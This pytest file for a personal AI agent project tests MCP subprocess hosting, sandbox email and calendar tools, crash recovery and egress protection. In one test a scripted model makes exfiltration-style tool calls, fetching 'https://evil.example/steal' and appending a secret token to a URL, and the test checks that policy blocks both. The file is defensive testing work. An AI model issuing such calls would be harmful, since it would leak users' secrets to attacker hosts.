"""Week 2 Ticket 02 测试：独立 stdio MCP 子进程托管、三套 MCP 服务、Egress 防护与 4 断点崩溃恢复。"""

from __future__ import annotations

import asyncio
import http.server
import json
import os
import subprocess
import sys
import threading
import time
from pathlib import Path
from typing import Any

import psutil
import pytest

from personal_agent.agent import ControlLoop
from personal_agent.db import (
    ConfigSnapshot,
    EventType,
    InvocationStatus,
    PolicyMode,
    RunStatus,
    RuntimeStore,
    SandboxStore,
    SingleWriterSQLite,
    TrustGroup,
)
from personal_agent.db.models import LLMResponse, ToolCallSpec
from personal_agent.mcp_servers import (
    MCPManager,
    MCPServerConfig,
    MCPTimeoutError,
)
from personal_agent.runtime import AgentWorker, CrashPoint
from personal_agent.tools import (
    ToolRegistry,
    build_default_mcp_manager,
    make_mcp_policy_provider,
    register_mcp_tools,
)

REPO_ROOT = Path(__file__).resolve().parents[1]
WORKER_CLI = Path(__file__).resolve().parent / "crash_worker_cli.py"


class ScriptedLLM:
    def __init__(self, responses: list[LLMResponse]) -> None:
        self.responses = list(responses)
        self.calls: list[list[dict[str, Any]]] = []

    async def chat_complete(
        self,
        *,
        messages: list[dict[str, Any]],
        tools: list[dict[str, Any]],
        config: ConfigSnapshot,
    ) -> LLMResponse:
        self.calls.append(list(messages))
        if not self.responses:
            raise AssertionError("ScriptedLLM ran out of scripted responses")
        return self.responses.pop(0)


def _cfg(registry: ToolRegistry) -> ConfigSnapshot:
    return ConfigSnapshot(
        base_url="https://api.openai.com/v1",
        model="gpt-4o-mini",
        temperature=0.0,
        prompt_version="v1.1",
        tool_schema_hash=registry.schema_hash(),
    )


def _wait_pids_gone(pids: list[int], timeout: float = 4.0) -> list[int]:
    """轮询确认所有给定的子进程 PID 均已退出，返回仍存活的 PID 列表。"""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        alive = [pid for pid in pids if psutil.pid_exists(pid)]
        if not alive:
            return []
        time.sleep(0.05)
    return [pid for pid in pids if psutil.pid_exists(pid)]


def test_mcp_servers_discovery_crud_and_clean_shutdown(tmp_path: Path) -> None:
    """验证 3 套 stdio MCP 工具发现（隐藏内部工具）、邮件草稿/通讯录/日历 CRUD 与优雅清理。"""

    async def _run() -> None:
        sb_db = SingleWriterSQLite(tmp_path / "sandbox.db")
        sandbox = SandboxStore(sb_db)
        await sandbox.init_schema()
        await sandbox.upsert_contact("alice@trusted.com", "Alice", TrustGroup.TRUSTED_CONTACT.value)
        sb_db.close()

        manager = build_default_mcp_manager(tmp_path / "sandbox.db")
        pids: list[int] = []
        async with manager:
            pids = manager.active_pids()
            assert len(pids) == 3

            email_tools = await manager.get("sandbox_email").list_tools()
            email_names = {t["name"] for t in email_tools}
            assert email_names == {"list_emails", "send_email", "save_draft", "list_contacts"}
            assert "_verify_idempotency" not in email_names

            cal_tools = await manager.get("sandbox_calendar").list_tools()
            assert {t["name"] for t in cal_tools} == {
                "list_calendar_events",
                "get_calendar_event",
                "create_calendar_event",
                "update_calendar_event",
                "delete_calendar_event",
            }

            page_tools = await manager.get("page_watcher").list_tools()
            assert {t["name"] for t in page_tools} == {
                "list_watched_pages",
                "register_watched_page",
                "fetch_webpage",
            }

            # 验证通过 MCP 保存草稿、查通讯录及幂等复放
            d1 = await manager.get("sandbox_email").call_tool(
                "save_draft",
                {
                    "_idempotency_key": "draft_idem_1",
                    "recipient": "alice@trusted.com",
                    "subject": "Draft S",
                    "body": "Draft B",
                },
            )
            d2 = await manager.get("sandbox_email").call_tool(
                "save_draft",
                {
                    "_idempotency_key": "draft_idem_1",
                    "recipient": "alice@trusted.com",
                    "subject": "Draft S",
                    "body": "Draft B",
                },
            )
            assert d1 == d2 and d1["folder"] == "DRAFT"

            contacts = await manager.get("sandbox_email").call_tool(
                "list_contacts",
                {"email": "alice@trusted.com"},
            )
            assert contacts["count"] == 1
            assert contacts["contacts"][0]["trust_group"] == "TRUSTED_CONTACT"

        # 退出上下文后，全部 3 个独立 MCP 子进程必须彻底退出无残留。
        assert _wait_pids_gone(pids) == []

    asyncio.run(_run())


def test_page_watcher_sandbox_live_http_rss_egress_and_truncation(tmp_path: Path) -> None:
    """验证 page_watcher SANDBOX 与真实 LIVE_HTTP/RSS 变化检测、UNTRUSTED Egress 拦截与超长输出截断。"""
    # 启动本地真实 HTTP/RSS 测试服务器（绑定 127.0.0.1），零外网依赖。
    state = {
        "rss": (
            '<?xml version="1.0" encoding="UTF-8"?>'
            "<rss><channel><item>"
            "<title>Release v1.0</title>"
            "<description>&lt;b&gt;Initial release&lt;/b&gt; "
            + ("details " * 400)
            + "</description></item></channel></rss>"
        )
    }

    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = state["rss"].encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/rss+xml; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    port = httpd.server_address[1]
    srv_thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    srv_thread.start()

    live_url = f"http://127.0.0.1:{port}/feed.xml"
    sandbox_url = "https://tracker.sandbox.local/price"

    async def _run() -> None:
        rt_db = SingleWriterSQLite(tmp_path / "runtime.db")
        sb_db = SingleWriterSQLite(tmp_path / "sandbox.db")
        store = RuntimeStore(rt_db)
        sandbox = SandboxStore(sb_db)
        try:
            await store.init_schema()
            await sandbox.init_schema()
            await sandbox.upsert_watched_page(
                url=sandbox_url,
                domain="tracker.sandbox.local",
                mode="SANDBOX",
                last_text="<div>Price: $100</div>",
            )
            await sandbox.upsert_watched_page(
                url=live_url,
                domain="127.0.0.1",
                mode="LIVE_HTTP",
            )

            manager = build_default_mcp_manager(
                tmp_path / "sandbox.db",
                allowed_domains={"127.0.0.1"},
            )
            async with manager:
                # 1. 验证 SANDBOX 模式哈希变化检测
                pw = manager.get("page_watcher")
                first = await pw.call_tool("fetch_webpage", {"url": sandbox_url})
                assert first["first_check"] is True and first["changed"] is False
                assert first["text"] == "Price: $100"

                second_same = await pw.call_tool("fetch_webpage", {"url": sandbox_url})
                assert second_same["changed"] is False

                await sandbox.set_sandbox_page_content(sandbox_url, "<h1>Price: $80</h1>")
                third_changed = await pw.call_tool("fetch_webpage", {"url": sandbox_url})
                assert third_changed["changed"] is True
                assert third_changed["text"] == "Price: $80"

                # 2. 验证真实 LIVE_HTTP RSS 抓取、变化检测、UNTRUSTED Egress 防护与输出截断
                registry = ToolRegistry()
                register_mcp_tools(registry, manager)

                llm = ScriptedLLM(
                    [
                        LLMResponse(
                            content=None,
                            tool_calls=[
                                # 访问已注册的真实本地 RSS 源 -> ALLOW_WITH_POLICY + 触发 TAINT_ELEVATED + 截断
                                ToolCallSpec(id="p1", name="fetch_webpage", arguments={"url": live_url}),
                                # UNTRUSTED 态拼接动态 query 参数试图外泄 -> DENY
                                ToolCallSpec(
                                    id="p2",
                                    name="fetch_webpage",
                                    arguments={"url": f"{live_url}?leak=secret_token"},
                                ),
                                # UNTRUSTED 态访问任意外部 URL -> DENY
                                ToolCallSpec(
                                    id="p3",
                                    name="fetch_webpage",
                                    arguments={"url": "https://evil.example/steal"},
                                ),
                            ],
                            total_tokens=120,
                        ),
                        LLMResponse(content="RSS checked; blocked exfiltration attempts.", total_tokens=20),
                    ]
                )

                loop = ControlLoop(
                    store=store,
                    llm_client=llm,
                    tool_registry=registry,
                    policy_mode=PolicyMode.V1_1_SINK_PROVENANCE,
                    policy_data_provider=make_mcp_policy_provider(manager),
                    allowed_domains={"127.0.0.1"},
                    tool_output_max_chars=260,
                )
                worker = AgentWorker(store=store, control_loop=loop)
                run = await store.create_run(f"Check feed {live_url}", _cfg(registry))
                assert await worker.run_once() == (run.id, RunStatus.SUCCEEDED)

                invs = {i.tool_call_id: i for i in await store.list_tool_invocations(run.id)}
                assert invs["p1"].status == InvocationStatus.SUCCEEDED
                assert invs["p1"].result is not None
                assert invs["p1"].result["mode"] == "LIVE_HTTP"
                assert "Release v1.0" in invs["p1"].result["text"]
                assert "<b>" not in invs["p1"].result["text"]
                assert "[TRUNCATED:" in (invs["p1"].truncated_result_text or "")

                assert invs["p2"].status == InvocationStatus.REJECTED
                assert "POLICY_DENIED" in (invs["p2"].error_message or "")
                assert invs["p3"].status == InvocationStatus.REJECTED

                # 更改 RSS 内容，再次通过 MCP 抓取应检测到 changed=True
                state["rss"] = (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    "<rss><channel><item><title>Release v2.0</title>"
                    "<description>Big update</description></item></channel></rss>"
                )
                live_updated = await pw.call_tool("fetch_webpage", {"url": live_url})
                assert live_updated["changed"] is True
                assert "Release v2.0" in live_updated["text"]
        finally:
            httpd.shutdown()
            httpd.server_close()
            rt_db.close()
            sb_db.close()

    asyncio.run(_run())


def test_mcp_timeout_circuit_breaker_kills_hung_subprocess_and_recovers(tmp_path: Path) -> None:
    """验证 MCP 子进程挂死超时后立即熔断强杀、无僵尸进程，且后续调用自动重建恢复。"""
    hung_script = tmp_path / "hung_mcp_server.py"
    hung_script.write_text(
        """
import json, sys, time
for line in sys.stdin:
    msg = json.loads(line)
    req_id = msg.get("id")
    method = msg.get("method")
    if req_id is None:
        continue
    if method == "initialize":
        resp = {"jsonrpc":"2.0","id":req_id,"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"hung","version":"1"}}}
    elif method == "tools/call":
        name = msg["params"]["name"]
        if name == "hang":
            time.sleep(30)
        resp = {"jsonrpc":"2.0","id":req_id,"result":{"content":[{"type":"text","text":"{\\"ok\\":true}"}],"structuredContent":{"ok":True},"isError":False}}
    else:
        resp = {"jsonrpc":"2.0","id":req_id,"result":{"tools":[]}}
    sys.stdout.write(json.dumps(resp) + "\\n")
    sys.stdout.flush()
""",
        encoding="utf-8",
    )

    async def _run() -> None:
        manager = MCPManager(
            [
                MCPServerConfig(
                    name="hung_test",
                    command=(sys.executable, str(hung_script)),
                    default_timeout_seconds=0.35,
                )
            ]
        )
        async with manager:
            client = manager.get("hung_test")
            first_pid = client.pid
            assert first_pid is not None

            with pytest.raises(MCPTimeoutError):
                await client.call_tool("hang", {}, timeout_seconds=0.35)

            # 卡死的子进程必须已被彻底终止无残留。
            assert _wait_pids_gone([first_pid]) == []

            # 下一次健康调用应自动拉起新的子进程并成功返回。
            ok = await client.call_tool("fast", {}, timeout_seconds=3.0)
            assert ok == {"ok": True}
            second_pid = client.pid
            assert second_pid is not None and second_pid != first_pid
        assert _wait_pids_gone([second_pid]) == []

    asyncio.run(_run())


def test_mcp_subprocess_self_crash_after_commit_reconciles_with_zero_duplicates(
    tmp_path: Path,
) -> None:
    """验证 MCP 子进程自身在写库提交后、回包前崩溃（os._exit(137)），Middleware 自动核实并零重复。"""

    async def _run() -> None:
        rt_db = SingleWriterSQLite(tmp_path / "runtime.db")
        sb_db = SingleWriterSQLite(tmp_path / "sandbox.db")
        store = RuntimeStore(rt_db)
        sandbox = SandboxStore(sb_db)
        try:
            await store.init_schema()
            await sandbox.init_schema()
            await sandbox.upsert_contact("alice@trusted.com", "Alice", TrustGroup.TRUSTED_CONTACT.value)

            # 配置 sandbox_email 子进程在 send_email 提交事务后立刻自杀 os._exit(137)。
            manager = build_default_mcp_manager(
                tmp_path / "sandbox.db",
                extra_env={"PA_MCP_CRASH_AFTER_COMMIT_TOOL": "send_email"},
            )
            async with manager:
                registry = ToolRegistry()
                register_mcp_tools(registry, manager)

                llm = ScriptedLLM(
                    [
                        LLMResponse(
                            content=None,
                            tool_calls=[
                                ToolCallSpec(
                                    id="tc_self_crash",
                                    name="send_email",
                                    arguments={
                                        "recipient": "alice@trusted.com",
                                        "subject": "Self-crash test",
                                        "body": "Must be verified cleanly",
                                    },
                                )
                            ],
                            total_tokens=60,
                        ),
                        LLMResponse(content="Verified sent once.", total_tokens=20),
                    ]
                )
                loop = ControlLoop(
                    store=store,
                    llm_client=llm,
                    tool_registry=registry,
                    policy_data_provider=make_mcp_policy_provider(manager),
                )
                worker = AgentWorker(store=store, control_loop=loop)
                run = await store.create_run("Email alice@trusted.com", _cfg(registry))
                assert await worker.run_once() == (run.id, RunStatus.SUCCEEDED)

                assert len(await sandbox.list_emails("SENT")) == 1
                invs = await store.list_tool_invocations(run.id)
                assert invs[0].status == InvocationStatus.VERIFIED
                events = await store.list_events(run.id)
                assert any(e.event_type == EventType.TOOL_VERIFIED for e in events)
        finally:
            rt_db.close()
            sb_db.close()

    asyncio.run(_run())


def _spawn_mcp_worker(
    *,
    runtime_db: Path,
    sandbox_db: Path,
    scenario: str,
    worker_id: str,
    pid_file: Path,
    crash_point: CrashPoint | None = None,
    crash_tool: str | None = None,
    lease_ttl: float = 0.25,
) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    env["PYTHONPATH"] = str(REPO_ROOT / "src")
    env.pop("PA_CRASH_POINT", None)
    env.pop("PA_CRASH_TOOL", None)
    if crash_point is not None:
        env["PA_CRASH_POINT"] = crash_point.value
    if crash_tool is not None:
        env["PA_CRASH_TOOL"] = crash_tool

    return subprocess.run(
        [
            sys.executable,
            str(WORKER_CLI),
            "--runtime-db",
            str(runtime_db),
            "--sandbox-db",
            str(sandbox_db),
            "--scenario",
            scenario,
            "--worker-id",
            worker_id,
            "--lease-ttl",
            str(lease_ttl),
            "--use-mcp",
            "--mcp-pid-file",
            str(pid_file),
        ],
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
    )


@pytest.mark.parametrize(
    "scenario,tool_name,seed_event",
    [
        ("insert_email", "send_email", False),
        ("update_calendar", "update_calendar_event", True),
        ("delete_calendar", "delete_calendar_event", True),
    ],
)
@pytest.mark.parametrize(
    "crash_point",
    [
        CrashPoint.BEFORE_TOOL_STARTED,
        CrashPoint.AFTER_TOOL_STARTED_BEFORE_EXECUTE,
        CrashPoint.AFTER_SANDBOX_COMMIT_BEFORE_RETURN,
        CrashPoint.AFTER_TOOL_RETURN_BEFORE_SUCCEEDED,
    ],
)
def test_mcp_four_crash_points_zero_duplicate_side_effects_and_zero_zombies(
    tmp_path: Path,
    scenario: str,
    tool_name: str,
    seed_event: bool,
    crash_point: CrashPoint,
) -> None:
    """独立 stdio MCP 子进程形态下跑通全部 4 断点 os._exit(137) 崩溃恢复，验证零重复且零僵尸 MCP 进程。"""
    runtime_db = tmp_path / "runtime.db"
    sandbox_db = tmp_path / "sandbox.db"
    pid_file_1 = tmp_path / "pids1.json"
    pid_file_2 = tmp_path / "pids2.json"

    async def _init() -> str:
        rt_db = SingleWriterSQLite(runtime_db)
        sb_db = SingleWriterSQLite(sandbox_db)
        store = RuntimeStore(rt_db)
        sandbox = SandboxStore(sb_db)
        try:
            await store.init_schema()
            await sandbox.init_schema()
            if seed_event:
                await sandbox.create_calendar_event(
                    idempotency_key="seed_evt_target",
                    title="Original Meeting",
                    start_time="2026-12-27T14:00:00Z",
                    end_time="2026-12-27T15:00:00Z",
                    event_id="evt_target",
                )
            cfg = ConfigSnapshot(
                base_url="https://api.openai.com/v1",
                model="gpt-4o-mini",
                temperature=0.0,
                prompt_version="v1.1",
                tool_schema_hash="mcp-crash-test",
            )
            run = await store.create_run(f"MCP crash {scenario}", cfg)
            return run.id
        finally:
            rt_db.close()
            sb_db.close()

    run_id = asyncio.run(_init())

    # 1. Worker #1 启动 3 个 stdio MCP 子进程并在目标断点处 os._exit(137) 硬崩溃。
    proc1 = _spawn_mcp_worker(
        runtime_db=runtime_db,
        sandbox_db=sandbox_db,
        scenario=scenario,
        worker_id="mcp-crash-1",
        pid_file=pid_file_1,
        crash_point=crash_point,
        crash_tool=tool_name,
        lease_ttl=0.25,
    )
    assert proc1.returncode == 137, f"Expected 137, got {proc1.returncode}: {proc1.stderr}"

    # 关键断言：即使 Worker #1 以 os._exit(137) 跳过 finally，所有 MCP 子进程仍被彻底清理无僵尸！
    pids1 = json.loads(pid_file_1.read_text(encoding="utf-8"))
    assert len(pids1) == 3
    assert _wait_pids_gone(pids1, timeout=4.0) == [], f"Zombie MCP processes leaked after crash: {pids1}"

    # 2. 等待租约过期后，Worker #2 启动新 MCP 子进程接管恢复。
    time.sleep(0.35)
    proc2 = _spawn_mcp_worker(
        runtime_db=runtime_db,
        sandbox_db=sandbox_db,
        scenario=scenario,
        worker_id="mcp-recover-2",
        pid_file=pid_file_2,
        lease_ttl=5.0,
    )
    assert proc2.returncode == 0, f"Recovery failed ({proc2.returncode}): {proc2.stderr}"
    pids2 = json.loads(pid_file_2.read_text(encoding="utf-8"))
    assert _wait_pids_gone(pids2, timeout=4.0) == [], f"Zombie MCP processes leaked after recovery: {pids2}"

    # 3. 断言终态完成、增/改/删零重复副作用与 WAL 完整性。
    async def _verify() -> None:
        rt_db = SingleWriterSQLite(runtime_db)
        sb_db = SingleWriterSQLite(sandbox_db)
        store = RuntimeStore(rt_db)
        sandbox = SandboxStore(sb_db)
        try:
            assert await store.integrity_check() == ["ok"]
            assert await sandbox.integrity_check() == ["ok"]

            run = await store.get_run(run_id)
            assert run is not None and run.status == RunStatus.SUCCEEDED

            invs = await store.list_tool_invocations(run_id)
            assert len(invs) == 1
            if crash_point in (
                CrashPoint.AFTER_SANDBOX_COMMIT_BEFORE_RETURN,
                CrashPoint.AFTER_TOOL_RETURN_BEFORE_SUCCEEDED,
            ):
                assert invs[0].status == InvocationStatus.VERIFIED
            else:
                assert invs[0].status == InvocationStatus.SUCCEEDED

            if scenario == "insert_email":
                assert len(await sandbox.list_emails("SENT")) == 1
            elif scenario == "update_calendar":
                evt = await sandbox.get_calendar_event("evt_target")
                assert evt is not None and evt["title"] == "Updated Once" and evt["version"] == 2
            elif scenario == "delete_calendar":
                assert await sandbox.get_calendar_event("evt_target") is None
                ledger = await sandbox.list_ledger_entries()
                assert len([e for e in ledger if e["operation"] == "delete_calendar_event"]) == 1
        finally:
            rt_db.close()
            sb_db.close()

    asyncio.run(_verify())
